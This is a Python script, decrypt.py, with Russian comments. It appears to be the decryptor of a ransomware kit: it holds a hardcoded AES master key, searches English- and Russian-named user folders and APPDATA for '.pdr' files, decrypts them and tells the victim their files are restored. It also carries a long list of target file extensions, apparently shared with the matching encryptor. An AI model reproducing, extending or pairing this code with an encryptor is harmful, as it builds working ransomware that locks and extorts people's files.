"""
decrypt.py — расшифровывает .pdr файлы.
Master вшит. Не требует .master, crypto.py, modules/.
Запуск: decrypt.exe [--silent]
"""
import sys
import os
import time
import ctypes
from pathlib import Path

# ============ ВШИТЫЙ MASTER ============
MASTER_HEX = "c8e126ea3ad362a9735088746c5c644f867888b75edb81075951eb25721d59b7"
MASTER = bytes.fromhex(MASTER_HEX)
# =======================================

EXT = ".pdr"
MAX_FILE_SIZE = 1024 * 1024 * 1024
MIN_FILE_SIZE = 64

TARGET_EXTS = {
    ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".pdf", ".txt",
    ".rtf", ".odt", ".ods", ".odp", ".csv", ".epub",
    ".jpg", ".jpeg", ".png", ".gif", ".bmp", ".tiff", ".raw", ".heic",
    ".mp3", ".wav", ".flac", ".aac", ".ogg",
    ".mp4", ".avi", ".mkv", ".mov", ".wmv", ".flv",
    ".zip", ".rar", ".7z", ".tar", ".gz", ".bz2", ".xz",
    ".db", ".sqlite", ".sql", ".mdb", ".accdb",
    ".py", ".js", ".ts", ".java", ".cs", ".cpp", ".h", ".hpp", ".php",
    ".rb", ".go", ".rs", ".swift", ".kt", ".json", ".yaml", ".yml",
    ".xml", ".ini", ".cfg", ".toml", ".env",
    ".key", ".pem", ".crt", ".pfx", ".p12", ".asc", ".gpg",
    ".psd", ".ai", ".svg", ".fig", ".xd", ".sketch",
    ".exe", ".dll", ".msi", ".bat", ".cmd", ".ps1", ".vbs",
}

def _user_dirs() -> list[Path]:
    out = []
    home = Path.home()
    for name in ("Desktop", "Documents", "Downloads", "Pictures",
                 "Music", "Videos", "OneDrive", "Favorites", "Contacts",
                 "Рабочий стол", "Документы", "Загрузки", "Изображения",
                 "Музыка", "Видео"):
        p = home / name
        if p.exists():
            out.append(p)
    appdata = os.getenv("APPDATA")
    if appdata:
        out.append(Path(appdata))
    return out

def msgbox(title: str, text: str, style: int = 0x40):
    try:
        ctypes.windll.user32.MessageBoxW(0, text, title, style)
    except Exception:
        pass

def _decrypt_file(path: Path, master: bytes) -> bool:
    try:
        from Crypto.Cipher import AES
        from Crypto.Protocol.KDF import PBKDF2
    except ImportError:
        # fallback без pycryptodome — не сработает
        return False

    try:
        if path.suffix.lower() != EXT:
            return False
        blob = path.read_bytes()
        if blob[:4] != b"PDR1":
            return False
        salt, nonce, tag, ct = blob[4:20], blob[20:32], blob[32:48], blob[48:]
        key = PBKDF2(master, salt, dkLen=32, count=100_000)
        plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        orig = path.with_suffix("")
        orig.write_bytes(plain)
        path.unlink()
        return True
    except Exception:
        return False

def decrypt_all(master: bytes) -> tuple[int, int]:
    ok, fail = 0, 0
    for root in _user_dirs():
        if not root.exists():
            continue
        for path in root.rglob(f"*{EXT}"):
            try:
                if _decrypt_file(path, master):
                    ok += 1
                    print(f"  ✅ {path}")
                else:
                    fail += 1
                    print(f"  ❌ {path}")
            except Exception as e:
                fail += 1
                print(f"  ⚠️ {path}: {e}")
    return ok, fail

def main():
    silent = "--silent" in sys.argv

    if len(MASTER) != 32:
        if not silent:
            msgbox("decrypt", f"bad master length: {len(MASTER)}", 0x10)
        sys.exit(1)

    print(f"master:   {MASTER.hex()}")
    print(f"length:   {len(MASTER)}")
    print(f"scanning: {', '.join(str(p) for p in _user_dirs())}")
    print("decrypting...")

    t0 = time.time()
    ok, fail = decrypt_all(MASTER)
    elapsed = time.time() - t0

    print(f"\n=== done ===")
    print(f"decrypted: {ok}")
    print(f"errors:    {fail}")

    if not silent:
        msgbox(
            "Готово",
            f"Твои файлы расшифрованы!\n\n"
            f"Файлов: {ok}\n"
            f"Ошибок: {fail}\n"
            f"Время: {elapsed:.1f} сек",
            0x40,
        )

    sys.exit(0)

if __name__ == "__main__":
    main()
